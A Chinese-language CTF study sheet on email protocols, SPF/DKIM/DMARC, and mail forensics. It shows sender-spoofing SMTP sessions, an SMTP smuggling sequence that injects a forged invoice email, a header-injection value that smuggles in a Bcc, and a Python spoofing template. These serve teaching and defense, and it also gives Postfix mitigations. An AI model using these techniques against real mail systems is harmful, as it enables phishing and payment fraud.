---
title: CTF Misc - 邮件协议、认证与取证
categories: ["misc"]
topics:
  - SMTP
  - IMAP
  - POP3
  - MIME
  - mail header
  - SPF
  - DKIM
  - DMARC
  - SMTP smuggling
  - email forensics
  - phishing analysis
signals:
  - SMTP
  - IMAP
  - SPF
  - DKIM
  - DMARC
  - .eml
  - mail header
  - MIME
  - Received
  - base64
  - swaks
  - .msg
load_when: 题目给 .eml/.msg/pst、邮件服务器或"伪造发件人"目标，需要解析 MIME、验证 SPF/DKIM/DMARC 或做邮件取证。
---

# CTF Misc - 邮件协议、认证与取证

> **适用版本**: Postfix 3.8+/Exim 4.96+、swaks 20240103+、Python 3.11（smtplib/email）、dkimpy 1.1+、pst-utils 0.6.76+、oletools 0.60+
> **最后更新**: 2026-11-29
> **覆盖**: SMTP/IMAP/POP3 命令与端口、RFC 5322 头、MIME 解码、SPF/DKIM/DMARC 与绕过、SMTP smuggling、头注入、.eml/.msg/pst 取证
> **参考**: RFC 5321/5322/7208/6376/7489、SEC Consult SMTP Smuggling、Postfix 官方说明

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [邮件栈与端口](#邮件栈与端口)
  - [RFC 5322 头与 Received 链](#rfc-5322-头与-received-链)
  - [MIME 结构与解码](#mime-结构与解码)
  - [SPF 原理与检查](#spf-原理与检查)
  - [DKIM 签名与验证](#dkim-签名与验证)
  - [DMARC 对齐与策略](#dmarc-对齐与策略)
  - [伪造与绕过路径](#伪造与绕过路径)
  - [SMTP smuggling](#smtp-smuggling)
  - [头注入与开放中继](#头注入与开放中继)
  - [邮件取证](#邮件取证)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

邮件题的入口是"一个文件"或"一台服务器"。先分清是**解析**（从邮件里挖 flag）、**伪造**（让服务器接受一封假信）、还是**取证**（还原谁在什么时候发了什么）。

| 材料 | 第一判断 | 第一动作 |
|---|---|---|
| `.eml` 单文件 | 纯文本，可直接读头 | `head -40`、`python -m email` 解析 |
| `.msg` | OLE/CFB 复合文档 | `file`、`oletools`、`msg-extractor` |
| `.pst` / `.ost` | Outlook 存储 | `readpst`、`pffexport` |
| 一个 IP/域名 + 端口 | 邮件服务器 | `swaks` 探 SMTP、`openssl s_client` 看证书 |
| 题面"伪造 admin@x 发信" | 认证绕过 | 先查 SPF/DKIM/DMARC 记录 |
| 一堆邮件截图 | 只能读头 | 提取 Message-ID、Received、时间 |

五分钟内确认：邮件是原始 RFC 822 还是被二次封装；`Content-Type` 是否 multipart；有没有附件与嵌套 `message/rfc822`；`Authentication-Results` 里三项认证各是什么结果；`Received` 链有几跳、方向是否合理。

```bash
file mail.eml && wc -c mail.eml
grep -aE '^(From|To|Subject|Date|Message-ID|Received|Authentication-Results):' mail.eml | head -20
python3 -c "import email,sys;m=email.message_from_binary_file(open('mail.eml','rb'));print(m.get_content_type(), m.is_multipart())"
```

## 核心知识点

### 邮件栈与端口

| 角色 | 协议 | 端口 | 说明 |
|---|---|---|---|
| MUA → MSA | SMTP submission | 587 | 需 AUTH + STARTTLS，最常用的发信入口 |
| MUA → MSA | SMTPS | 465 | 隐式 TLS，先握手再说话 |
| MTA ↔ MTA | SMTP | 25 | 服务器间中继，通常只做 IP/域名校验 |
| 收信 | IMAP / IMAPS | 143 / 993 | 保留文件夹结构，CTF 里常见"读某个邮箱" |
| 收信 | POP3 / POP3S | 110 / 995 | 只下载收件箱 |

SMTP 会话骨架（记住顺序即可手写）：

```
EHLO attacker.example
250-mail.example
250-SIZE 10240000
250 AUTH PLAIN LOGIN
MAIL FROM:<ceo@victim.example>
RCPT TO:<hr@victim.example>
DATA
Subject: hello
From: ceo@victim.example

body
.
QUIT
```

关键命令：`EHLO`（扩展）、`AUTH`、`STARTTLS`、`MAIL FROM`（信封发件人）、`RCPT TO`（信封收件人）、`DATA`（正文，以 `<CR><LF>.<CR><LF>` 结束）、`BDAT`（CHUNKING 分块）、`VRFY`/`EXPN`（枚举，常被关闭）。

CTF 里"信封"和"头部"必须分清：SPF 查的是 `MAIL FROM` 域，用户看到的是 `From:` 头，两者不一致正是钓鱼的入口。

### RFC 5322 头与 Received 链

必看头字段：

| 头 | 作用 | 陷阱 |
|---|---|---|
| `Received` | 每一跳的接收记录，**最上面是最新** | 从下往上读才是投递路径 |
| `Return-Path` | 信封发件人，退信地址 | 可被接收方重写 |
| `From` / `Sender` / `Reply-To` | 展示发件人与回复地址 | 三者可完全不同 |
| `Message-ID` | 全局唯一标识 | 可用来跨库关联、判断是否伪造 |
| `Date` | 发信时间 | 与 Received 时间戳可矛盾 |
| `Authentication-Results` | 接收方给出的 SPF/DKIM/DMARC 结论 | 只是"接收方的说法"，可被伪造 |
| `DKIM-Signature` | 签名头 | `d=` 域与 From 域不一致则 DMARC 不过 |

一条 `Received` 的典型结构：

```
Received: from mx1.sender.example (mx1.sender.example [203.0.113.10])
        by mx.receiver.example (Postfix) with ESMTPS id 4ABCD123
        for <hr@receiver.example>; Mon, 1 Jun 2026 10:00:00 +0800
```

读法：`from` 是上一跳自报的名字，方括号里是它自报的 IP（可伪造），只有**最下面一跳**（由接收方自己写入）可信。若中间跳的 `by` 与下一跳的 `from` 对不上，说明有跳被删除或拼接。

### MIME 结构与解码

`Content-Type: multipart/mixed; boundary="----=_Part_1"` 之下按 `--boundary` 分段，最后以 `--boundary--` 结束。常见子类型：`multipart/alternative`（text/plain 与 text/html 二选一）、`multipart/related`（HTML 内嵌图片）、`message/rfc822`（整封嵌套邮件，CTF 高频藏 flag 点）。

| 编码 | 头 | 解码 |
|---|---|---|
| base64 | `Content-Transfer-Encoding: base64` | `base64.b64decode`，注意换行 |
| quoted-printable | `quoted-printable` | `quopri.decodestring`，`=E4=B8=AD` |
| 7bit/8bit | 无 | 原样，注意 charset |
| RFC 2047 头编码 | `=?utf-8?B?...?=` | `email.header.decode_header` |

附件文件名在 `Content-Disposition: attachment; filename="..."`，也可能在 `Content-Type: name=`；中文名常是 RFC 2047 编码，不解码会得到乱码文件名。

嵌套是常见套路：外层 `multipart/mixed` → 内层 `message/rfc822` → 再一层 base64 的 zip，密码写在正文里。

### SPF 原理与检查

SPF 是一条 TXT 记录，声明"哪些 IP 有权用这个域发信"：

```
victim.example.  TXT  "v=spf1 ip4:203.0.113.0/24 include:_spf.google.com -all"
```

检查对象是**信封发件人的域**（`MAIL FROM`），不是 `From:`。机制：`ip4/ip6`、`a`、`mx`、`include`、`exists`、`ptr`（已废弃）、`all`；限定符 `+`(pass) `-`(fail) `~`(softfail) `?`(neutral)。RFC 7208 限制 DNS 查询 10 次，超过即 `permerror`。

```bash
dig +short TXT victim.example
dig +short TXT _spf.google.com
```

CTF 里最常见的错误是"只改 `From:` 头"：SPF 看信封，所以能过；但没有 DMARC 时接收方可能照样收下，这正是题目要你利用的点。

### DKIM 签名与验证

签名头：

```
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed; d=victim.example;
    s=selector1; h=from:to:subject:date:message-id; bh=...; b=...
```

验证流程：取 `d=` 与 `s=` → 查 `selector1._domainkey.victim.example` 的 TXT → 得到 `p=` 公钥 → 按 `c=` 规范化头与体 → 校验 `b=`。

| 字段 | 含义 | 攻击面 |
|---|---|---|
| `d=` | 签名域 | 与 From 域不同则 DMARC 不对齐 |
| `s=` | 选择器 | 枚举历史选择器可找旧密钥 |
| `h=` | 参与签名的头列表 | 未签名的头可被随意加 |
| `l=` | 只签名正文前 l 字节 | 可在末尾追加内容 |
| `x=` | 过期时间 | 过期签名仍可能被接受 |

`l=` 截断是经典绕过：签名只覆盖前 N 字节，攻击者在正文末尾追加钓鱼内容，签名仍然有效。CTF 里给一封"签名有效但内容被追加"的邮件，答案往往就是指出 `l=`。

### DMARC 对齐与策略

```
_dmarc.victim.example.  TXT  "v=DMARC1; p=reject; sp=quarantine; adkim=s; aspf=r; pct=100; rua=mailto:dmarc@victim.example"
```

DMARC 要求 SPF 或 DKIM **至少一项通过且与 `From:` 域对齐**：

- `aspf=r` 宽松：`MAIL FROM` 的子域也算对齐；`aspf=s` 严格：必须完全相同。
- `adkim=r/s` 同理作用于 `d=`。
- `p=` 作用于主域，`sp=` 作用于子域，`pct=` 是采样比例。
- 无 DMARC 记录 = 接收方自由裁量，通常"能过就收"。

判定表：

| SPF | DKIM | 对齐 | 结果 |
|---|---|---|---|
| pass | 无 | aspf=r 且子域 | pass |
| fail | pass 且 d= 对齐 | — | pass |
| pass | pass 但 d= 不对齐 | 不对齐 | fail（走 p=） |
| none | none | — | 取决于接收方 |

### 伪造与绕过路径

| 路径 | 前提 | 做法 |
|---|---|---|
| 无 DMARC / `p=none` | 目标域未部署 | 直接 `swaks` 伪造 From |
| SPF `~all` | 软失败 | 多数接收方仍投递或进垃圾箱 |
| 相似域 | 注册 `victim-example.com` | 配合显示名伪造 |
| 子域未设 `sp` | 主域 reject、子域继承宽松 | 从 `mail.victim.example` 发 |
| DKIM `l=` 截断 | 签名带 `l=` | 追加正文 |
| 重放 | 签名未绑时间/无法撤销 | 原样重发旧邮件 |
| SMTP smuggling | 收发两端 EOD 解释不同 | 见下节 |
| 头注入 | 应用把用户输入拼进头 | 插入 `Bcc:`/新 `From:` |
| 开放中继 | MTA 配置错误 | 直接中继任意域 |

### SMTP smuggling

核心：**发信端与收信端对"数据结束"的解释不同**。标准是 `<CR><LF>.<CR><LF>`，但很多实现容忍 `<LF>.<LF>`、`<LF>.<CR><LF>`、`<CR>.<CR>`。

```
MAIL FROM:<attacker@attacker.example>
RCPT TO:<victim@target.example>
DATA
Subject: benign
From: attacker@attacker.example

hello
.
MAIL FROM:<ceo@victim.example>     <- 被"走私"的第二封信
RCPT TO:<hr@target.example>
DATA
Subject: urgent
From: ceo@victim.example

pay this invoice
.
QUIT
```

发信端只看到一封信，收信端看到两封；第二封的 `MAIL FROM` 属于发信端域名，SPF 自然通过。

已公开的三个 CVE（Postfix/Exim/Sendmail，2023-12 披露）：

| 软件 | CVE | 说明 |
|---|---|---|
| Postfix | CVE-2023-51764 | 默认接受裸 `<LF>` |
| Sendmail | CVE-2023-51765 | 历史兼容行为 |
| Exim | CVE-2023-51766 | 同上 |

Postfix 的修复配置（官方文档给出）：

```ini
# main.cf
smtpd_forbid_bare_newline = normalize
smtpd_forbid_bare_newline_exclusions = $mynetworks
# 旧版本等价写法：smtpd_forbid_bare_newline = yes
```

临时缓解还可以 `smtpd_data_restrictions = reject_unauth_pipelining` 加 `smtpd_discard_ehlo_keywords = chunking, silent-discard`。CTF 里若给一台可配置的 MTA 与一个"必须收到两封信"的 checker，优先试 `<CR>.<CR>` 与 `<LF>.<CR><LF>` 两种序列。

### 头注入与开放中继

头注入发生在应用把用户输入直接拼进头字段时：

```python
# 危险写法：subject 来自用户
msg = f"Subject: {subject}\r\nFrom: bot@local\r\n\r\nbody"
```

若 `subject = "hi\r\nBcc: attacker@evil"`，就多出一个密送收件人；`\r\n\r\n` 还能提前结束头部，把整段正文替换成新的 MIME 结构。现代框架（如 Python `EmailMessage` 的部分接口）会拒绝含换行的头值，但 `smtplib.sendmail` 本身不做校验，自己拼字符串就会中招。

开放中继测试：

```bash
swaks --server mail.target --from a@evil.example --to victim@gmail.com --header "Subject: relay test"
# 若返回 250 且外部邮箱收到，则为开放中继
```

枚举与探测：

```bash
swaks --server mail.target --to postmaster@target --quit-after RCPT
openssl s_client -connect mail.target:25 -starttls smtp -crlf
```

### 邮件取证

| 目标 | 数据源 | 方法 |
|---|---|---|
| 投递路径 | `Received` 链 | 从下往上逐跳核对 IP/域名/时间 |
| 发件人真实来源 | 最底部 Received 的 IP | whois/ASN、反查 PTR |
| 时间线 | `Date` + 各跳 Received | 注意时区偏移与时钟漂移 |
| 客户端 | `X-Mailer`、`User-Agent`、`Message-ID` 格式 | 指纹比对 |
| 附件 | MIME part | 算哈希、`file`、`olevba`、`binwalk` |
| 隐藏收件人 | 原始头里的 `Bcc`、`Delivered-To` | 只存在于原始邮件，客户端不显示 |
| 账号活动 | `.pst/.ost` | `readpst -r` 导出为 eml 后批量解析 |

`.msg` 是 OLE 复合文档，正文与头在 `__substg1.0_` 流里；`.pst` 用 `readpst` 或 `pffexport` 导出。两者都不要用文本编辑器硬看。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/算法层（RFC 5321/5322 的协议语义、SPF/DKIM/DMARC 的判定逻辑是否仍成立）｜L2 实现/库层（Postfix 3.8/3.9、Exim 4.96、dkimpy 1.1、Python 的 smtplib 与 email 包）｜L3 工具/环境层（swaks 20240103、pst-utils 0.6.76、oletools 0.60 的平台依赖）｜L4 题型/出题层（「解 .eml 拿 flag」是否已被「给一台 Postfix 靶场判走私与伪造」取代）。
- **L1｜RFC 5322 头与 Received 链**：仍然成立。头字段语义、Received 要自下而上读、只有最下面一跳由接收方自己写入，这几条没变；Authentication-Results 只是接收方的自述，2023 年后的钓鱼题仍然靠伪造它或删跳来骗人，判据是中间跳的 by 与下一跳的 from 对不对得上。
- **L1｜SPF 与 DMARC 的对齐**：窗口收窄。SPF 查的始终是 MAIL FROM 域、10 次 DNS 查询上限与 -all 语义未修订，但 2024-02 起 Gmail 与 Yahoo 对日发 5000 封以上的发件人强制 DMARC 并通过 SPF/DKIM 对齐，纯伪造 From 在真实链路上很难落地；CTF 里仍按 RFC 7489 判策略值，但先看对齐比先看策略更快。
- **L1｜DKIM 的 ed25519-sha256**：条件可用。RFC 8463 早在 2018 年就标准化了 ed25519 签名，公共邮箱的支持到 2023 年后仍不齐；验签脚本要按 DKIM-Signature 的 a 字段决定加载 RSA 还是 Ed25519 公钥，dkimpy 1.1 两种都能算，别再假设一定是 rsa-sha256。
- **L1｜SMTP smuggling**：窗口收窄。SEC Consult 在 2023-12 披露的 LF 点 LF 走私，在 Postfix 3.9（2024-03）默认 `smtpd_forbid_bare_newline = normalize` 之后失效，3.8.1/3.7.6/3.6.10/3.5.20 只是回移了补丁且默认仍为 no；靶场跑 3.7 及以下就还能打，Exim 与 Sendmail 以各自发布说明为准。
- **L2｜Python 3.12 移除 smtpd**：已失效。2023-10 的 3.12 起 `import smtpd` 直接 ModuleNotFoundError，用标准库搭假 MTA 收信的老脚本整体作废；替代是 aiosmtpd，2024 年后的题解基本默认装它，这也是本地复现投递链最省事的路径。
- **L2｜smtplib 的 STARTTLS 默认校验**：条件可用。3.12 与 3.13 的 SMTP.starttls 在不传 context 时不校验证书链，对着自签靶场发信反而省事，对着真实服务器必须显式传 `ssl.create_default_context()`；这个默认值从 3.x 起就没改，2023 年后的脚本仍容易在这里把信发到错误的地方。
- **L2｜email 包的解析策略**：窗口收窄。3.12 起 email.policy 的默认策略对非法头更严格，`get_payload(decode=True)` 遇到未声明 charset 的 8bit 体时可能返回 None，旧脚本假设一定拿到 bytes 会在这一行崩；取证脚本要么显式指定 compat32，要么在 decode 失败时回退到原始 payload。
- **L2｜pst-utils 与 oletools**：条件可用。readpst 0.6.76 之后对 Outlook 2016+ 的 Unicode PST 仍能解，.ost 脱离原账户后价值有限；oletools 0.60（2023）的 olevba 与 oleobj 对 .msg 里的 OLE 流仍有效，但 .msg 的附件要先抽出来再看类型，不能直接当 .eml 读。
- **L3｜swaks 20240103 的 TLS 开关**：仍然成立。`--tls` 与 `--tls-verify` 分开控制是否加密、是否校验证书，`--tlsc` 走隐式 TLS，对着 587 与 465 两个端口各试一次仍是最快的判活方法，靶场里比手敲 openssl s_client 高效。
- **L4｜题型重心**：仍然成立。从「解 .eml 拿 flag」扩到「给 docker-compose 起的 Postfix 加 opendkim 靶场判走私与伪造」，2023 年后更常考协议行为而不是纯文本解析，SMTP 会话顺序与认证结果头比任何编码细节都更值钱。
- **验证**：`swaks --to x@y --server host:587` 看是否回 250 以及响应里的 Authentication-Results，`dig TXT example.com` 数一遍 SPF 的 include 层数，再 `python -c "import smtpd"` 应报 ModuleNotFoundError 以确认环境是 3.12 以上；三条都符合预期，说明本文的投递与认证路径在当前环境成立。

## 攻击链与解题流程

**Step 1：定性。** `file` + 头 40 行，判断是解析题还是伪造题。解析题直接进 Step 4。

**Step 2：查认证记录。** `dig TXT` 查 SPF、`_dmarc`、`selector._domainkey`；记录 `p=`、`sp=`、`adkim/aspf`、是否有 `l=`。这一步决定伪造可行性。

**Step 3：构造/绕过。** 有开放中继直接中继；无 DMARC 直接伪造；有 DMARC 找子域、相似域、`l=` 截断或 smuggling。用 `swaks` 一条命令验证，不要写脚本。

**Step 4：解析邮件。** 用 `email` 库遍历 part，递归处理 `message/rfc822`，解码 base64/QP，保存附件并 `file` 识别。flag 常在附件、正文 HTML 注释、或嵌套邮件的头里。

**Step 5：取证补全。** 需要"谁发的/什么时候"时，按 Received 链还原路径，用最底部 IP 反查，时间统一到 UTC 后排序。

**Step 6：验证。** 伪造题以"接收方返回 250 且 checker 收到"为准；解析题以"解出的 flag 能被校验器接受"为准，不要凭"看起来像"下结论。

## 常见变体与绕过

| 变体 | 现象 | 对策 |
|---|---|---|
| 双重 base64 | 解一次还是乱码 | 循环解码直到可打印 |
| 头里藏 base64 | Subject 是一长串 | 先 RFC 2047 解码，再试 base64 |
| 附件是嵌套 eml | 附件打开又是一封信 | 递归解析，记录层数 |
| zip 加密 | 附件需密码 | 密码常在正文/主题/文件名 |
| 时区陷阱 | 时间对不上 | 全部转 UTC，检查 `+0800` 与 `-0000` |

## 工具与脚本模板

**模板 A：递归解析并导出附件**

```python
import email, os, sys
from email import policy

def walk(msg, depth=0, out="parts"):
    os.makedirs(out, exist_ok=True)
    for i, part in enumerate(msg.walk() if depth == 0 else msg.iter_parts()):
        ctype = part.get_content_type()
        if part.is_multipart():
            continue
        payload = part.get_payload(decode=True)
        if payload is None:
            continue
        name = part.get_filename() or f"{depth}_{i}.{ctype.split('/')[-1]}"
        name = email.utils.unquote(name).replace("/", "_")
        path = os.path.join(out, name)
        open(path, "wb").write(payload)
        print(f"[{depth}] {ctype} -> {path} ({len(payload)} bytes)")

msg = email.message_from_binary_file(open(sys.argv[1], "rb"), policy=policy.default)
walk(msg)
```

**模板 B：最小伪造发信**

```python
import smtplib
from email.message import EmailMessage
msg = EmailMessage()
msg["From"] = "CEO <ceo@victim.example>"
msg["To"] = "hr@target.example"
msg["Subject"] = "urgent"
msg.set_content("pay now")
with smtplib.SMTP("mail.target", 25) as s:
    s.send_message(msg)          # 信封默认取 From，可另传 from_addr
```

**模板 C：DKIM 验证**

```python
import dkim
raw = open("mail.eml", "rb").read()
print("dkim ok:", dkim.verify(raw))     # 需要能解析 DNS
```

## 易错点与验证

- **信封与头混淆**：SPF 查 `MAIL FROM`，显示的是 `From:`，改错地方会得到"看起来成功但没收到"。
- **Received 方向读反**：最上面是最新一跳，从下往上才是路径。
- **base64 含换行**：`b64decode` 默认丢弃非字母表字符，但带 `validate=True` 会抛异常，别开。
- **附件名 RFC 2047**：不解码会得到 `=?gb2312?B?...?=`。
- **`Authentication-Results` 可伪造**：它是接收方写的头，攻击者可以自带一个假的；只有你自己查 DNS 得到的结论才算数。
- **DMARC 只作用于 From 域**：`Reply-To` 不受约束，这是钓鱼常用手法。
- **时间戳**：Received 里是本地时间带偏移，排序前统一 UTC。

## 进阶方向

- DKIM 重放与 `x=` 过期语义；选择器枚举与旧密钥残留。
- SMTP smuggling 的变体：BDAT 走私、bounce smuggling（参考 SEC Consult 后续研究）。
- 与 [web-client-side-xss.md](web-client-side-xss.md) 联动：Webmail 的 HTML 邮件就是 XSS 面。
- 与 [forensics-network.md](forensics-network.md) 联动：pcap 里重建 SMTP 会话比读 .eml 更接近真相。
- 大规模邮件语料的时间线聚类（发件基础设施指纹）。

## 参考来源

- [RFC 5321: Simple Mail Transfer Protocol](https://www.rfc-editor.org/rfc/rfc5321) — 访问于 2026-11-29
- [RFC 5322: Internet Message Format](https://www.rfc-editor.org/rfc/rfc5322) — 访问于 2026-11-29
- [RFC 7208: Sender Policy Framework](https://www.rfc-editor.org/rfc/rfc7208) — 访问于 2026-11-29
- [RFC 6376: DomainKeys Identified Mail](https://www.rfc-editor.org/rfc/rfc6376) — 访问于 2026-11-29
- [RFC 7489: DMARC](https://www.rfc-editor.org/rfc/rfc7489) — 访问于 2026-11-29
- [SEC Consult: SMTP Smuggling - Spoofing E-Mails Worldwide](https://sec-consult.com/blog/detail/smtp-smuggling-spoofing-e-mails-worldwide/) — 访问于 2026-11-29
- [Postfix: SMTP Smuggling](https://www.postfix.org/smtp-smuggling.html) — 访问于 2026-11-29
- [swaks (GitHub)](https://github.com/jetmore/swaks) — 访问于 2026-11-29